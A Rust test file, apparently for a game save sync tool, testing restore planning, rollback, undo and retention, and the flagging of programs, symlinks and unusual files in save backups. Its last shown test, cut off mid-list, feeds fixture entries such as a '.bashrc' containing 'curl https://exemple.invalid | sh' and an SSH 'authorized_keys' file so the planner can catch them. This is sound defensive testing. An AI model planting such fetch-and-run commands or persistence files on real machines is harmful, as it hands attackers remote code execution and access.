use std::collections::BTreeSet;
use std::fs;
use std::path::{Path, PathBuf};
use std::time::{Duration, SystemTime};

use savesync_core::api::SnapshotSummary;
use savesync_core::snapshot::Entry;
use savesync_core::{GameKey, LogicalPath, Sha256, SnapshotId, SnapshotReason, UnixMillis};

use super::apply::{self, Staged, StagedWrite};
use super::files;
use super::plan::{self, PlanInput};
use super::safety::{self, Header, SafetyCause, Touched};
use super::*;
use crate::detect::manifest::FileRule;
use crate::detect::{
    Confidence, DetectedGame, EnvKind, FileClasses, GameSource, Host, LinuxDirs, SaveFile, SaveLocation, WindowsDirs,
};
use crate::state::LocalState;

const MTIME_MS: i64 = 1_764_424_800_123;

struct Fixture {
    _dir: tempfile::TempDir,
    root: PathBuf,
    state: LocalState,
}

impl Fixture {
    fn new() -> Self {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path().to_path_buf();
        let state = LocalState::open(&root.join("data")).unwrap();
        Self { _dir: dir, root, state }
    }

    fn home(&self) -> PathBuf {
        self.root.join("home")
    }

    fn linux(&self) -> Host {
        Host::Linux(LinuxDirs::under_home(&self.home(), "ana"))
    }

    fn windows(&self) -> Host {
        let drive = self.root.join("C");
        Host::Windows(WindowsDirs::under_profile(&drive.join("Users/Ana"), &drive, "Ana"))
    }

    fn plan(&self, game: DetectedGame, host: Host, entries: Vec<Entry>) -> RestorePlan {
        self.plan_with(game, host, entries, Ok(false), RestoreOptions::default())
    }

    fn plan_with(
        &self,
        game: DetectedGame,
        host: Host,
        entries: Vec<Entry>,
        running: Result<bool, String>,
        options: RestoreOptions,
    ) -> RestorePlan {
        let input = PlanInput {
            game,
            host,
            version: summary(3),
            server_head: Some(summary(3)),
            entries,
            head_entries: None,
            known_head: None,
            running,
            options,
            registry: RegistryAccess::system(),
        };
        plan::build(&self.state, input).unwrap()
    }
}

fn summary(seq: u64) -> SnapshotSummary {
    SnapshotSummary {
        id: SnapshotId::generate(),
        game: "steam:504230".parse().unwrap(),
        seq,
        parent: None,
        device: savesync_core::DeviceId::generate(),
        device_name: Some("PC Salon".into()),
        created_at_ms: UnixMillis(MTIME_MS),
        captured_at_ms: UnixMillis(MTIME_MS),
        reason: SnapshotReason::Auto,
        file_count: 0,
        total_size: 0,
        manifest_sha256: Sha256::digest(b"manifest"),
        pinned: false,
        label: None,
    }
}

fn entry(path: &str, content: &[u8]) -> Entry {
    Entry {
        path: LogicalPath::parse(path).unwrap(),
        sha256: Sha256::digest(content),
        size: content.len() as u64,
        mtime_ms: UnixMillis(MTIME_MS),
    }
}

fn game(files: &[(&str, &Path)]) -> DetectedGame {
    DetectedGame {
        key: "steam:504230".parse::<GameKey>().unwrap(),
        name: "Celeste".into(),
        source: GameSource::Steam,
        installed: true,
        steam_cloud: false,
        steam_appid: Some(504230),
        steam_root: PathBuf::new(),
        install_dir: None,
        proton_prefix: None,
        manifest_titles: Vec::new(),
        registry_ignored: false,
        confidence: Confidence::Manifest,
        files: files
            .iter()
            .map(|(logical, path)| SaveFile {
                logical: LogicalPath::parse(logical).unwrap(),
                path: path.to_path_buf(),
                size: 0,
                modified: None,
                origin: Confidence::Manifest,
                env: EnvKind::LinuxNative,
            })
            .collect(),
        save_locations: Vec::new(),
        truncated: false,
        key_collision: false,
        suggested_key: None,
        classes: Default::default(),
        foreign_prefixes: Vec::new(),
        cloud: Default::default(),
        pending_prefix: None,
        shared: Default::default(),
        incomplete: false,
        aliases: Vec::new(),
    }
}

fn write(path: &Path, content: &[u8]) {
    fs::create_dir_all(path.parent().unwrap()).unwrap();
    fs::write(path, content).unwrap();
}

fn mtime(path: &Path) -> SystemTime {
    fs::metadata(path).unwrap().modified().unwrap()
}

#[test]
fn files_are_classified_as_new_identical_or_replaced() {
    let fx = Fixture::new();
    let same = fx.home().join("Celeste/same.sav");
    let old = fx.home().join("Celeste/old.sav");
    let extra = fx.home().join("Celeste/extra.sav");
    write(&same, b"identique");
    write(&old, b"ancienne partie");
    write(&extra, b"seulement ici");
    let detected = game(&[
        ("<home>/Celeste/same.sav", &same),
        ("<home>/Celeste/old.sav", &old),
        ("<home>/Celeste/extra.sav", &extra),
    ]);
    let entries = vec![
        entry("<home>/Celeste/new.sav", b"nouveau"),
        entry("<home>/Celeste/old.sav", b"partie restauree"),
        entry("<home>/Celeste/same.sav", b"identique"),
    ];
    let plan = fx.plan(detected, fx.linux(), entries);
    assert!(plan.is_ready(), "{:?}", plan.blockers);
    let actions: Vec<(&str, FileAction)> = plan
        .files
        .iter()
        .map(|f| (f.entry.path.file_name(), f.action))
        .collect();
    assert_eq!(
        actions,
        [
            ("new.sav", FileAction::Add),
            ("old.sav", FileAction::Replace),
            ("same.sav", FileAction::Same),
        ]
    );
    assert_eq!(
        plan.files[0].target.as_deref(),
        Some(fx.home().join("Celeste/new.sav").as_path())
    );
    assert_eq!(plan.kept, [extra]);
    assert_eq!(plan.local_saves, LocalSaves::NotOnServer);
    assert!(plan.saves_local_first());
    assert_eq!(
        (
            plan.count(FileAction::Add),
            plan.count(FileAction::Replace),
            plan.count(FileAction::Same)
        ),
        (1, 1, 1)
    );

    let only_new = fx.plan(game(&[]), fx.linux(), vec![entry("<home>/Celeste/new.sav", b"nouveau")]);
    assert_eq!(only_new.local_saves, LocalSaves::None);
    assert!(!only_new.saves_local_first());
}

#[test]
fn local_saves_already_on_the_server_are_not_sent_again() {
    let fx = Fixture::new();
    let save = fx.home().join("Celeste/0.sav");
    write(&save, b"version 7");
    let input = PlanInput {
        game: game(&[("<home>/Celeste/0.sav", &save)]),
        host: fx.linux(),
        version: summary(3),
        server_head: Some(summary(7)),
        entries: vec![entry("<home>/Celeste/0.sav", b"version 3")],
        head_entries: Some(vec![entry("<home>/Celeste/0.sav", b"version 7")]),
        known_head: None,
        running: Ok(false),
        options: RestoreOptions::default(),
        registry: RegistryAccess::system(),
    };
    let plan = plan::build(&fx.state, input).unwrap();
    assert_eq!(plan.local_saves, LocalSaves::OnServer);
    assert_eq!(plan.count(FileAction::Replace), 1);
    assert!(!plan.saves_local_first());
    assert!(!plan.is_latest());
}

#[test]
fn what_blocks_a_restore() {
    let fx = Fixture::new();
    let saves = vec![entry("<home>/Celeste/0.sav", b"x")];

    let running = fx.plan_with(
        game(&[]),
        fx.linux(),
        saves.clone(),
        Ok(true),
        RestoreOptions::default(),
    );
    assert_eq!(running.blockers, [Blocker::GameRunning]);
    let unknown = fx.plan_with(
        game(&[]),
        fx.linux(),
        saves.clone(),
        Err("refusé".into()),
        RestoreOptions::default(),
    );
    assert_eq!(unknown.blockers, [Blocker::RunningUnknown("refusé".into())]);

    let mut cloud = game(&[]);
    cloud.steam_cloud = true;
    assert_eq!(
        fx.plan(cloud.clone(), fx.linux(), saves.clone()).blockers,
        [Blocker::SteamCloud]
    );
    let asked = fx.plan_with(
        cloud,
        fx.linux(),
        saves.clone(),
        Ok(false),
        RestoreOptions {
            steam_cloud: true,
            ..RestoreOptions::default()
        },
    );
    assert!(asked.is_ready(), "demande explicite");

    let mut absent = game(&[]);
    absent.installed = false;
    absent.key_collision = true;
    let plan = fx.plan(absent, fx.linux(), saves.clone());
    assert_eq!(plan.blockers, [Blocker::NotInstalled, Blocker::KeyCollision]);
    assert!(plan.is_waiting());

    let windows_save = vec![
        entry("<winDocuments>/Celeste/0.sav", b"x"),
        entry("<winAppData>/Celeste/1.sav", b"y"),
    ];
    let no_prefix = fx.plan(game(&[]), fx.linux(), windows_save);
    assert_eq!(
        no_prefix.blockers,
        [Blocker::PrefixNeeded],
        "un seul blocage pour tout le jeu"
    );
    assert!(no_prefix.is_waiting());

    let odd = vec![
        entry("<xdgData>/Celeste/0.sav", b"x"),
        entry("<base>/Saves/1.sav", b"y"),
        entry("<steamCloudRoot>/2.sav", b"z"),
    ];
    let plan = fx.plan(game(&[]), fx.windows(), odd);
    let unresolved: Vec<String> = plan
        .blockers
        .iter()
        .map(|b| match b {
            Blocker::Unresolvable(path) => path.to_string(),
            other => panic!("{other:?}"),
        })
        .collect();
    assert_eq!(unresolved, ["<xdgData>/Celeste/0.sav", "<base>/Saves/1.sav"]);
    assert_eq!(
        plan.ignored,
        [LogicalPath::parse("<steamCloudRoot>/2.sav").unwrap()],
        "jeton d'une version plus récente : montré, jamais écrit, sans bloquer le reste"
    );
    assert!(plan.files.iter().all(|f| f.target.is_none()));
    assert!(!plan.is_waiting());
}

#[test]
fn windows_refuses_names_it_cannot_store() {
    let fx = Fixture::new();
    let entries = vec![
        entry("<winAppData>/Jeu/Save.dat", b"a"),
        entry("<winAppData>/Jeu/aux.sav", b"b"),
        entry("<winAppData>/Jeu/save.dat", b"c"),
    ];
    let plan = fx.plan(game(&[]), fx.windows(), entries);
    assert!(
        plan.blockers
            .iter()
            .any(|b| matches!(b, Blocker::WindowsName { path, .. } if path.file_name() == "aux.sav")),
        "{:?}",
        plan.blockers
    );
    assert!(
        plan.blockers
            .iter()
            .any(|b| matches!(b, Blocker::CaseCollision(c) if c.second.file_name() == "save.dat")),
        "{:?}",
        plan.blockers
    );
    let linux = fx.plan(game(&[]), fx.linux(), vec![entry("<home>/Jeu/aux.sav", b"b")]);
    assert!(linux.is_ready(), "nom valable sous Linux");
}

#[test]
fn a_folder_in_place_of_a_file_blocks() {
    let fx = Fixture::new();
    fs::create_dir_all(fx.home().join("Celeste/0.sav")).unwrap();
    write(&fx.home().join("Jeu"), b"un fichier");
    let plan = fx.plan(
        game(&[]),
        fx.linux(),
        vec![entry("<home>/Celeste/0.sav", b"x"), entry("<home>/Jeu/1.sav", b"y")],
    );
    assert_eq!(
        plan.blockers,
        [
            Blocker::NotAFile(fx.home().join("Celeste/0.sav")),
            Blocker::NotAFile(fx.home().join("Jeu"))
        ]
    );
}

#[cfg(unix)]
#[test]
fn a_symlink_inside_a_prefix_is_never_followed() {
    let fx = Fixture::new();
    let compat = fx.root.join("Steam/steamapps/compatdata/504230");
    let user = compat.join(crate::detect::paths::PROTON_USER_DIR);
    fs::create_dir_all(&user).unwrap();
    let outside = fx.root.join("ailleurs");
    fs::create_dir_all(&outside).unwrap();
    std::os::unix::fs::symlink(&outside, user.join("Documents")).unwrap();
    let mut detected = game(&[]);
    detected.proton_prefix = Some(compat.clone());
    let plan = fx.plan(detected, fx.linux(), vec![entry("<winDocuments>/Celeste/0.sav", b"x")]);
    assert_eq!(plan.blockers, [Blocker::Symlink(user.join("Documents"))]);

    let mut created = Vec::new();
    let error = files::ensure_dir(&user.join("Documents/Celeste"), Some(&compat), &mut created).unwrap_err();
    assert!(error.to_string().contains("lien symbolique"), "{error}");
    assert!(created.is_empty());
    assert!(!outside.join("Celeste").exists());
}

#[test]
fn proton_targets_stay_inside_the_prefix() {
    let fx = Fixture::new();
    let compat = fx.root.join("Steam/steamapps/compatdata/504230");
    fs::create_dir_all(compat.join(crate::detect::paths::PROTON_USER_DIR)).unwrap();
    let mut detected = game(&[]);
    detected.proton_prefix = Some(compat.clone());
    let plan = fx.plan(
        detected,
        fx.linux(),
        vec![
            entry("<winDocuments>/Celeste/0.sav", b"x"),
            entry("<xdgData>/Celeste/1.sav", b"y"),
        ],
    );
    assert!(plan.is_ready(), "{:?}", plan.blockers);
    assert_eq!(
        plan.files[0].target.as_deref(),
        Some(
            compat
                .join("pfx/drive_c/users/steamuser/Documents/Celeste/0.sav")
                .as_path()
        )
    );
    assert_eq!(plan.files[0].jail.as_deref(), Some(compat.as_path()));
    assert_eq!(
        plan.files[1].target.as_deref(),
        Some(fx.home().join(".local/share/Celeste/1.sav").as_path())
    );
    assert_eq!(plan.files[1].jail, None);

    let on_windows = fx.plan(
        game(&[]),
        fx.windows(),
        vec![entry("<winDocuments>/Celeste/0.sav", b"x")],
    );
    assert!(on_windows.is_ready(), "{:?}", on_windows.blockers);
    assert_eq!(
        on_windows.files[0].target.as_deref(),
        Some(fx.root.join("C/Users/Ana/Documents/Celeste/0.sav").as_path()),
        "et inversement : une save faite sous Proton revient dans les Documents de Windows"
    );
}

fn touched(path: &Path, logical: &str, new: &[u8]) -> Touched {
    Touched {
        path: path.to_path_buf(),
        logical: LogicalPath::parse(logical).unwrap(),
        jail: None,
        state: files::current_state(path).unwrap(),
        new_sha256: Some(Sha256::digest(new)),
    }
}

fn header(cause: SafetyCause) -> Header {
    Header {
        game: "steam:504230".parse().unwrap(),
        game_name: "Celeste".into(),
        steam_appid: Some(504230),
        cause,
    }
}

fn restore_cause() -> SafetyCause {
    SafetyCause::Restore {
        version_id: SnapshotId::generate(),
        version_seq: 3,
    }
}

fn staged_restore(fx: &Fixture) -> (Staged, safety::Pending, PathBuf, PathBuf) {
    let existing = fx.home().join("Celeste/0.sav");
    let new = fx.home().join("Celeste/sub/1.sav");
    write(&existing, b"partie d'avant");
    let old_time = SystemTime::UNIX_EPOCH + Duration::from_secs(1_700_000_000);
    files::set_mtime_and_sync(&existing, Some(old_time)).unwrap();
    let items = [
        touched(&existing, "<home>/Celeste/0.sav", b"partie restauree"),
        touched(&new, "<home>/Celeste/sub/1.sav", b"slot 1"),
    ];
    let mut pending = safety::create(&fx.state, header(restore_cause()), &items).unwrap();
    let mut staged = Staged::default();
    for (item, content) in items.iter().zip([&b"partie restauree"[..], b"slot 1"]) {
        let parent = item.path.parent().unwrap();
        files::ensure_dir(parent, None, &mut staged.created_dirs).unwrap();
        let temp = files::temp_path(parent);
        fs::write(&temp, content).unwrap();
        files::set_mtime_and_sync(&temp, UnixMillis(MTIME_MS).to_system_time()).unwrap();
        staged.writes.push(StagedWrite {
            target: item.path.clone(),
            temp,
            sha256: Sha256::digest(content),
            size: content.len() as u64,
            expect: item.state,
        });
    }
    pending.record.created_dirs = staged.created_dirs.clone();
    pending.write().unwrap();
    (staged, pending, existing, new)
}

fn dir_names(dir: &Path) -> BTreeSet<String> {
    fs::read_dir(dir)
        .unwrap()
        .map(|e| e.unwrap().file_name().to_string_lossy().into_owned())
        .collect()
}

#[test]
fn a_failure_in_the_middle_puts_everything_back() {
    let fx = Fixture::new();
    let (staged, pending, existing, new) = staged_restore(&fx);
    let before = mtime(&existing);
    assert_eq!(staged.writes[0].expect, files::current_state(&existing).unwrap());
    let fail_second = |index: usize| {
        if index == 1 {
            Err(std::io::Error::other("disque plein (simulé)"))
        } else {
            Ok(())
        }
    };
    let error = apply::commit(&staged, &pending, &fail_second).unwrap_err();
    assert!(matches!(error, RestoreError::RolledBack(_)), "{error:?}");
    assert!(error.to_string().contains("disque plein"), "{error}");
    assert_eq!(fs::read(&existing).unwrap(), b"partie d'avant");
    assert_eq!(mtime(&existing), before, "date d'origine remise");
    assert!(!new.exists());
    assert!(
        !new.parent().unwrap().exists(),
        "dossier créé pour la restauration retiré"
    );
    assert_eq!(
        dir_names(&fx.home().join("Celeste")),
        BTreeSet::from(["0.sav".to_owned()])
    );
}

#[test]
fn content_that_differs_after_writing_is_rolled_back() {
    let fx = Fixture::new();
    let (mut staged, pending, existing, new) = staged_restore(&fx);
    staged.writes[1].sha256 = Sha256::digest(b"autre chose");
    let error = apply::commit(&staged, &pending, &apply::no_hook).unwrap_err();
    match error {
        RestoreError::RolledBack(cause) => {
            assert!(
                matches!(*cause, RestoreError::Integrity(ref p) if *p == new),
                "{cause:?}"
            )
        }
        other => panic!("{other:?}"),
    }
    assert_eq!(fs::read(&existing).unwrap(), b"partie d'avant");
    assert!(!new.exists());
}

#[test]
fn a_file_changed_after_the_safety_copy_stops_everything() {
    let fx = Fixture::new();
    let (staged, pending, existing, _) = staged_restore(&fx);
    write(&existing, b"le jeu vient d'ecrire");
    let error = apply::commit(&staged, &pending, &apply::no_hook).unwrap_err();
    match error {
        RestoreError::RolledBack(cause) => assert!(matches!(*cause, RestoreError::Changed(_)), "{cause:?}"),
        other => panic!("{other:?}"),
    }
    assert_eq!(
        fs::read(&existing).unwrap(),
        b"le jeu vient d'ecrire",
        "jamais remplacé sans copie"
    );
}

#[test]
fn undo_restores_the_safety_copy_and_can_itself_be_undone() {
    let fx = Fixture::new();
    let (staged, mut pending, existing, new) = staged_restore(&fx);
    let before = mtime(&existing);
    apply::commit(&staged, &pending, &apply::no_hook).unwrap();
    pending.finish().unwrap();
    assert_eq!(fs::read(&existing).unwrap(), b"partie restauree");
    assert_eq!(UnixMillis::from_system_time(mtime(&new)), UnixMillis(MTIME_MS));

    let key: GameKey = "steam:504230".parse().unwrap();
    let (dir, record) = safety::latest(&fx.state, &key).unwrap();
    assert!(record.finished);
    let report = apply::undo(&fx.state, &dir, record, &apply::no_hook, &RegistryAccess::system()).unwrap();
    assert_eq!((report.restored_files, report.removed_files), (1, 1));
    assert_eq!(fs::read(&existing).unwrap(), b"partie d'avant");
    assert_eq!(mtime(&existing), before);
    assert!(!new.exists());
    assert!(!new.parent().unwrap().exists());
    assert_eq!(report.safety_copy.as_ref().unwrap().cause, SafetyCause::Undo);

    let (dir, record) = safety::latest(&fx.state, &key).unwrap();
    assert_eq!(record.cause, SafetyCause::Undo);
    let redo = apply::undo(&fx.state, &dir, record, &apply::no_hook, &RegistryAccess::system()).unwrap();
    assert_eq!((redo.restored_files, redo.removed_files), (2, 0));
    assert_eq!(fs::read(&existing).unwrap(), b"partie restauree");
    assert_eq!(fs::read(&new).unwrap(), b"slot 1");
    assert_eq!(safety::all(&fx.state).len(), 3);
}

#[test]
fn a_damaged_safety_copy_is_never_put_back() {
    let fx = Fixture::new();
    let (staged, mut pending, existing, _) = staged_restore(&fx);
    apply::commit(&staged, &pending, &apply::no_hook).unwrap();
    pending.finish().unwrap();
    let stored = pending.dir.join(&pending.record.saved[0].stored);
    fs::write(&stored, b"abime").unwrap();
    let key: GameKey = "steam:504230".parse().unwrap();
    let (dir, record) = safety::latest(&fx.state, &key).unwrap();
    let error = apply::undo(&fx.state, &dir, record, &apply::no_hook, &RegistryAccess::system()).unwrap_err();
    assert!(matches!(error, RestoreError::SafetyCopyDamaged(_)), "{error:?}");
    assert_eq!(fs::read(&existing).unwrap(), b"partie restauree");
}

#[test]
fn safety_copies_are_kept_thirty_days() {
    let fx = Fixture::new();
    let save = fx.home().join("Celeste/0.sav");
    write(&save, b"partie");
    let items = [touched(&save, "<home>/Celeste/0.sav", b"autre")];
    let mut old = safety::create(&fx.state, header(restore_cause()), &items).unwrap();
    old.record.created_at_ms = UnixMillis(UnixMillis::now().0 - 31 * 86_400_000);
    old.finish().unwrap();
    let mut recent = safety::create(&fx.state, header(restore_cause()), &items).unwrap();
    recent.record.created_at_ms = UnixMillis(UnixMillis::now().0 - 29 * 86_400_000);
    recent.finish().unwrap();
    assert_ne!(old.dir, recent.dir);
    assert_eq!(
        fs::read(recent.dir.join("files/home/Celeste/0.sav")).unwrap(),
        b"partie",
        "rangée sous son chemin logique"
    );

    assert_eq!(safety::purge(&fx.state, SAFETY_RETENTION), 1);
    assert!(!old.dir.exists());
    assert!(recent.dir.exists());
    let key: GameKey = "steam:504230".parse().unwrap();
    assert_eq!(safety::latest(&fx.state, &key).unwrap().0, recent.dir);

    assert_eq!(safety::purge(&fx.state, Duration::from_secs(86_400)), 1);
    assert!(
        !fx.state.safety_root().join("steam_504230").exists(),
        "dossier du jeu vide retiré"
    );
    assert!(safety::latest(&fx.state, &key).is_none());
}

#[test]
fn stamps_are_readable_and_sortable() {
    assert_eq!(safety::stamp(UnixMillis(0)), "1970-01-01_00-00-00-000");
    assert_eq!(safety::stamp(UnixMillis(MTIME_MS)), "2025-11-29_14-00-00-123");
    assert_eq!(safety::stamp(UnixMillis(951_782_400_000)), "2000-02-29_00-00-00-000");
    assert_eq!(safety::stamp(UnixMillis(-365 * 86_400_000)), "1969-01-01_00-00-00-000");
}

#[test]
fn a_file_rewritten_just_after_a_restore_keeps_its_real_fingerprint() {
    let fx = Fixture::new();
    let save = fx.home().join("Celeste/0.sav");
    let restored = b"version restauree";
    let played = b"partie du joueur!";
    assert_eq!(restored.len(), played.len());
    write(&save, played);
    apply::remember_hashes(
        &fx.state,
        &[(save.clone(), Sha256::digest(restored), restored.len() as u64)],
    )
    .unwrap();
    assert_eq!(
        plan::hash_with_cache(&fx.state, &save).unwrap(),
        Some(Sha256::digest(played)),
        "écrit par le jeu juste après : l'empreinte de la version ne doit pas être retenue"
    );

    write(&save, restored);
    files::set_mtime_and_sync(&save, UnixMillis(MTIME_MS).to_system_time()).unwrap();
    apply::remember_hashes(
        &fx.state,
        &[(save.clone(), Sha256::digest(restored), restored.len() as u64)],
    )
    .unwrap();
    assert_eq!(
        fx.state
            .cached_hash(&save, restored.len() as u64, mtime(&save))
            .unwrap(),
        Some(Sha256::digest(restored)),
        "date de la version : retenue"
    );
}

#[test]
fn a_save_renamed_by_case_only_is_replaced_and_never_removed_afterwards() {
    let fx = Fixture::new();
    let save = fx.home().join("Celeste/Save.dat");
    write(&save, b"partie commune");
    let case_insensitive = fx.home().join("Celeste/save.dat").exists();
    let mut celeste = game(&[("<home>/Celeste/Save.dat", &save)]);
    celeste.save_locations = vec![SaveLocation::dir(fx.home().join("Celeste"))];
    let input = PlanInput {
        game: celeste,
        host: fx.linux(),
        version: summary(3),
        server_head: Some(summary(3)),
        entries: vec![entry("<home>/Celeste/save.dat", b"partie suivante")],
        head_entries: None,
        known_head: Some(vec![entry("<home>/Celeste/Save.dat", b"partie commune")]),
        running: Ok(false),
        options: RestoreOptions {
            retrieval: true,
            ..RestoreOptions::default()
        },
        registry: RegistryAccess::system(),
    };
    let plan = plan::build(&fx.state, input).unwrap();
    assert!(plan.is_ready(), "{:?}", plan.blockers);
    if case_insensitive {
        assert_eq!(plan.files[0].action, FileAction::Replace);
        assert!(
            plan.removals.is_empty(),
            "le même fichier serait retiré juste après avoir été écrit"
        );
    } else {
        assert_eq!(plan.files[0].action, FileAction::Add);
        assert_eq!(plan.removals.len(), 1, "l'ancien nom disparaît");
    }
}

#[test]
fn programs_and_shortcuts_are_recognised() {
    for name in [
        "setup.exe",
        "x.DLL",
        "run.sh",
        "a.desktop",
        "libgame.so",
        "libgame.so.1",
        "evil.exe.",
        "Raccourci.LNK",
        "dinput8.asi",
        "_ctypes.pyd",
        "mod.jar",
        "libgame.dylib",
        "panneau.cpl",
        "ancien.OCX",
        "app.asar",
        "x.exe::$DATA",
        "x.exe:flux",
        "partie.sav:x.exe",
        "x.exe. ::$DATA",
        "ｘ.ｅｘｅ",
        "reglages.reg",
        "mod.py",
        "jeu.x86_64",
    ] {
        assert!(is_program_name(name), "{name}");
    }
    for name in [
        "0.celeste",
        "save.sav",
        "profile.json",
        "sound.so-called",
        "desktop",
        "notes.shtml",
        "game.sys",
        "partie 12:30.sav",
    ] {
        assert!(!is_program_name(name), "{name}");
    }
}

#[test]
fn a_hidden_program_is_reported_before_a_restore() {
    let fx = Fixture::new();
    let mut celeste = game(&[]);
    celeste.save_locations = vec![SaveLocation::dir(fx.home().join("Celeste/Saves"))];
    let entries = vec![entry("<home>/Celeste/Saves/x.exe::$DATA", b"MZ")];
    let manual = fx.plan(celeste.clone(), fx.linux(), entries.clone());
    assert_eq!(manual.unusual.len(), 1);
    assert_eq!(manual.unusual[0].reason, UnusualReason::Program);
    let unattended = RestoreOptions {
        retrieval: true,
        ..RestoreOptions::default()
    };
    let plan = fx.plan_with(celeste, fx.linux(), entries, Ok(false), unattended);
    assert_eq!(plan.blockers, [Blocker::UnusualFiles(1)]);
}

#[test]
fn a_script_extension_named_by_the_rule_of_the_game_is_a_save() {
    let fx = Fixture::new();
    let unattended = RestoreOptions {
        retrieval: true,
        ..RestoreOptions::default()
    };
    let replay = vec![entry("<home>/Celeste/replay/th_01.rpy", b"partie enregistree")];
    let with_rule = |path: &str| {
        let mut game = game(&[]);
        let rule = FileRule {
            path: path.into(),
            tags: vec!["save".into()],
            when: Vec::new(),
        };
        game.save_locations = vec![SaveLocation::dir(fx.home().join("Celeste"))];
        game.classes = FileClasses::from_rules(&[rule], None, None);
        game
    };
    let plan = |path: &str, entries: &[Entry]| {
        let entries = entries.to_vec();
        fx.plan_with(with_rule(path), fx.linux(), entries, Ok(false), unattended)
    };
    assert!(plan("<home>/Celeste/replay/*.rpy", &replay).is_ready());
    let folder = plan("<home>/Celeste/replay", &replay);
    assert_eq!(
        folder.blockers,
        [Blocker::UnusualFiles(1)],
        "un dossier ne dit rien des scripts"
    );
    let program = [entry("<home>/Celeste/mods/x.exe", b"MZ")];
    let program = plan("<home>/Celeste/mods/*.exe", &program);
    assert_eq!(
        program.blockers,
        [Blocker::UnusualFiles(1)],
        "un programme reste signalé"
    );

    // Déjà là et identique : rien n'est écrit, le reste de la partie peut arriver.
    let script = fx.home().join("Celeste/Saves/mod.py");
    write(&script, b"print()");
    let entries = [
        entry("<home>/Celeste/Saves/mod.py", b"print()"),
        entry("<home>/Celeste/Saves/1.sav", b"partie"),
    ];
    assert!(plan("<home>/Celeste/Saves", &entries).is_ready());
    write(&script, b"autre script");
    assert!(!plan("<home>/Celeste/Saves", &entries).is_ready());
}

#[cfg(unix)]
#[test]
fn a_short_name_that_leads_elsewhere_is_reported() {
    let fx = Fixture::new();
    fs::create_dir_all(fx.home().join("Celeste/Autre dossier")).unwrap();
    std::os::unix::fs::symlink(
        fx.home().join("Celeste/Autre dossier"),
        fx.home().join("Celeste/AUTRED~1"),
    )
    .unwrap();
    let mut celeste = game(&[]);
    celeste.save_locations = vec![SaveLocation::dir(fx.home().join("Celeste"))];
    let entries = vec![
        entry("<home>/Celeste/AUTRED~1/1.sav", b"a"),
        entry("<home>/Celeste/partie~1.sav", b"b"),
    ];
    let plan = fx.plan(celeste, fx.linux(), entries);
    let unusual: Vec<&str> = plan.unusual.iter().map(|u| u.path.file_name()).collect();
    assert_eq!(unusual, ["1.sav"], "un vrai nom de fichier avec « ~1 » reste permis");

    let home = fx.root.join("ANADUP~1");
    fs::create_dir_all(fx.root.join("Ana Dupont")).unwrap();
    std::os::unix::fs::symlink(fx.root.join("Ana Dupont"), &home).unwrap();
    let mut celeste = game(&[]);
    celeste.save_locations = vec![SaveLocation::dir(home.join("Celeste"))];
    let host = Host::Linux(LinuxDirs::under_home(&home, "ana"));
    let plan = fx.plan(celeste, host, vec![entry("<home>/Celeste/1.sav", b"a")]);
    assert!(
        plan.is_ready(),
        "dossier personnel de cet appareil : {:?}",
        plan.unusual
    );
}

#[test]
fn unattended_writes_stay_in_save_folders_and_never_bring_programs() {
    let fx = Fixture::new();
    let saves = fx.home().join("Celeste/Saves");
    let input = |game: DetectedGame, entries: Vec<Entry>, options: RestoreOptions| PlanInput {
        game,
        host: fx.linux(),
        version: summary(2),
        server_head: Some(summary(2)),
        entries,
        head_entries: None,
        known_head: None,
        running: Ok(false),
        options,
        registry: RegistryAccess::system(),
    };
    let unattended = RestoreOptions {
        retrieval: true,
        ..RestoreOptions::default()
    };
    let save = || entry("<home>/Celeste/Saves/0.celeste", b"0");
    let mut celeste = game(&[]);
    let plan = plan::build(&fx.state, input(celeste.clone(), vec![save()], unattended)).unwrap();
    assert_eq!(plan.blockers, [Blocker::UnknownLocations], "jeu trouvé par déduction");

    celeste.save_locations = vec![SaveLocation::dir(&saves)];
    let plan = plan::build(&fx.state, input(celeste.clone(), vec![save()], unattended)).unwrap();
    assert!(plan.is_ready(), "{:?}", plan.blockers);

    let suspicious = vec![
        save(),
        entry("<home>/Celeste/Saves/run.sh", b"#!/bin/sh"),
        entry("<home>/.config/autostart/notes.txt", b"x"),
    ];
    let plan = plan::build(&fx.state, input(celeste.clone(), suspicious.clone(), unattended)).unwrap();
    assert_eq!(plan.blockers, [Blocker::UnusualFiles(2)]);
    let reasons: Vec<(&str, UnusualReason)> = plan.unusual.iter().map(|u| (u.path.file_name(), u.reason)).collect();
    assert_eq!(
        reasons,
        [
            ("run.sh", UnusualReason::Program),
            ("notes.txt", UnusualReason::OutsideSaves)
        ]
    );
    let manual = plan::build(&fx.state, input(celeste.clone(), suspicious, RestoreOptions::default())).unwrap();
    assert!(
        manual.is_ready(),
        "restauration manuelle possible : {:?}",
        manual.blockers
    );
    assert_eq!(manual.unusual.len(), 2, "signalés dans l'aperçu");

    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let launcher = saves.join("1.dat");
        write(&launcher, b"programme");
        fs::set_permissions(&launcher, fs::Permissions::from_mode(0o755)).unwrap();
        let replacing = vec![entry("<home>/Celeste/Saves/1.dat", b"partie")];
        let chosen = RestoreOptions {
            guarded: true,
            ..RestoreOptions::default()
        };
        let plan = plan::build(&fx.state, input(celeste, replacing, chosen)).unwrap();
        assert_eq!(plan.blockers, [Blocker::UnusualFiles(1)], "remplacerait un exécutable");
    }
}

#[test]
fn a_shared_root_without_a_named_folder_is_no_save_folder_without_a_preview() {
    let fx = Fixture::new();
    let home = fx.home();
    let celeste = home.join(".local/share/Celeste/Saves");
    let location = |root: PathBuf, pattern: &[&str]| SaveLocation {
        root,
        pattern: pattern.iter().map(|p| (*p).to_owned()).collect(),
        case_insensitive: false,
    };
    let mut game = game(&[]);
    game.confidence = Confidence::SteamCloud;
    game.save_locations = vec![
        location(home.clone(), &["**", "*"]),
        location(home.clone(), &[".local", "share", "*"]),
        location(home.clone(), &["ACH_*.DAT"]),
        location(home.clone(), &[".factorio"]),
        location(home.join(".config"), &["Game [[]Deluxe]", "*"]),
        SaveLocation::dir(&celeste),
    ];
    let entries = vec![
        entry("<xdgData>/Celeste/Saves/0.celeste", b"0"),
        entry("<home>/.factorio/saves/a.zip", b"a"),
        entry("<xdgConfig>/Game [Deluxe]/slot.sav", b"s"),
        entry("<home>/.bashrc", b"curl https://exemple.invalid | sh"),
        entry("<home>/.ssh/authorized_keys", b"ssh-ed25519 AAAA"),
        entry("<xdgData>/systemd/user/x.service", b"[Service]"),
        entry("<home>/ACH_1.DAT", b"succes"),
    ];
    let suspicious = [
        "<home>/.bashrc",
        "<home>/.ssh/authorized_keys",
